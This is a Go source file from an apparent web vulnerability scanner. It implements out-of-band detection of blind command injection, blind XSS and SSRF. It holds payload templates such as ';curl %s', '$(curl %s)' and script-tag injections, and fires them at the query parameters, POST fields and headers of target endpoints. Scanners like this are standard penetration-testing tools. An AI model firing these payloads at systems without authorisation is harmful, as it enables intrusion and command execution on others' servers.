package webvuln

import (
	"context"
	"fmt"
	"net/url"
	"sync"
	"time"

	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

// acuMonitorScanner is the out-of-band blind-vulnerability scanner. It mirrors
// Acunetix's AcuMonitor technique: inject uniquely-tokenised callback payloads
// across every input surface (query, request headers, POST body), then correlate
// any callback to the exact endpoint/parameter/class that triggered it.
//
// It detects what in-band scanners cannot: blind/stored XSS, blind OS command
// injection, header-based SSRF, and blind SSRF — none of which change the direct
// HTTP response.
type acuMonitorScanner struct{}

func NewAcuMonitorScanner() Scanner       { return &acuMonitorScanner{} }
func (s *acuMonitorScanner) Name() string { return "acumonitor" }

// %s is replaced by the full http://host/token callback URL.
var (
	oobRCETemplates = []string{
		";curl %s", "|curl %s", "`curl %s`", "$(curl %s)", ";wget -q %s", "&&curl %s",
	}
	oobXSSTemplates = []string{
		`"><script src=%s></script>`,
		`<img src=%s onerror=0>`,
		`<svg/onload="this.src='%s'">`,
	}
)

// oobHeaderInjections lists headers worth poisoning with a callback, and the
// vulnerability class a callback through them proves.
var oobHeaderInjections = []struct {
	header string
	class  string
	// tmpl renders the header value from the callback URL ("%s").
	tmpl string
}{
	{"User-Agent", "blind_xss", `<script src=%s></script>`},
	{"Referer", "ssrf", `%s`},
	{"X-Forwarded-Host", "host_header_injection", `%s`},
	{"X-Forwarded-For", "ssrf", `%s`},
	{"True-Client-IP", "ssrf", `%s`},
	{"X-Wap-Profile", "ssrf", `%s`},
}

func (s *acuMonitorScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	oob := defaultOOB()
	if !oob.Ready() {
		logger.Warn("acumonitor: OOB listener unavailable — skipping blind scan")
		return nil
	}

	var tokens []string
	var tmu sync.Mutex
	addToken := func(t string) {
		tmu.Lock()
		tokens = append(tokens, t)
		tmu.Unlock()
	}

	var wg sync.WaitGroup
	sem := make(chan struct{}, 12)

	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			u, err := url.Parse(endpoint)
			if err != nil {
				return
			}

			// ── 1. Header-surface injections (one request per header) ─────────
			for _, hi := range oobHeaderInjections {
				token, cbURL, ok := oob.Register(hi.class, endpoint, hi.header, "header")
				if !ok {
					continue
				}
				addToken(token)
				headers := map[string]string{hi.header: fmt.Sprintf(hi.tmpl, cbURL)}
				fireOOB(ctx, "GET", endpoint, "", headers)
			}

			// ── 2. Query + POST surface injections (per parameter) ────────────
			params := u.Query()
			for param := range params {
				for class, tmpls := range map[string][]string{
					"blind_rce": oobRCETemplates,
					"blind_xss": oobXSSTemplates,
					"ssrf":      {"%s"},
				} {
					for _, tmpl := range tmpls {
						// Query string surface
						if t, cb, ok := oob.Register(class, endpoint, param, "query"); ok {
							addToken(t)
							fireOOB(ctx, "GET", buildFuzzedURL(u, param, fmt.Sprintf(tmpl, cb)), "", nil)
						}
						// POST form surface (modern apps rarely take input via query)
						if t, cb, ok := oob.Register(class, endpoint, param, "post-form"); ok {
							addToken(t)
							form := url.Values{param: {fmt.Sprintf(tmpl, cb)}}.Encode()
							fireOOB(ctx, "POST", endpoint, form,
								map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
						}
					}
				}
			}
		}(ep)
	}
	wg.Wait()

	// ── 3. Wait for callbacks, then correlate ─────────────────────────────────
	// Blind/stored bugs can call back seconds (or longer) later; give a window.
	grace := 8 * time.Second
	if deadline, ok := ctx.Deadline(); ok {
		if d := time.Until(deadline) - time.Second; d < grace && d > 0 {
			grace = d
		}
	}
	time.Sleep(grace)

	var findings []types.Finding
	seen := map[string]bool{} // dedupe endpoint+param+class
	for _, token := range tokens {
		hit, ok := oob.Collect(token, 0)
		if !ok {
			continue
		}
		md, _ := oob.Meta(token)
		key := md.Class + "|" + md.Endpoint + "|" + md.Param + "|" + md.Surface
		if seen[key] {
			continue
		}
		seen[key] = true

		findings = append(findings, types.Finding{
			Type:  md.Class,
			Value: md.Endpoint,
			Meta: map[string]any{
				"parameter":   md.Param,
				"surface":     md.Surface,
				"type":        "out-of-band",
				"method":      "acumonitor",
				"callback":    hit.Path,
				"remote_addr": hit.RemoteAddr,
				"token":       token,
				"note":        "out-of-band callback received — blind vulnerability confirmed",
			},
		})
		logger.Info("acumonitor: %s confirmed via OOB at %s param=%s surface=%s from %s",
			md.Class, md.Endpoint, md.Param, md.Surface, hit.RemoteAddr)
	}
	return findings
}

// fireOOB sends one fire-and-forget request; we only care about the side effect
// (a callback to the OOB listener), never the direct response.
func fireOOB(ctx context.Context, method, rawURL, body string, headers map[string]string) {
	tCtx, cancel := context.WithTimeout(ctx, 8*time.Second)
	defer cancel()
	_, _ = httpengine.Execute(tCtx, httpengine.JSONRequest{
		Method:  method,
		URL:     rawURL,
		RawBody: body,
		Headers: headers,
	})
}
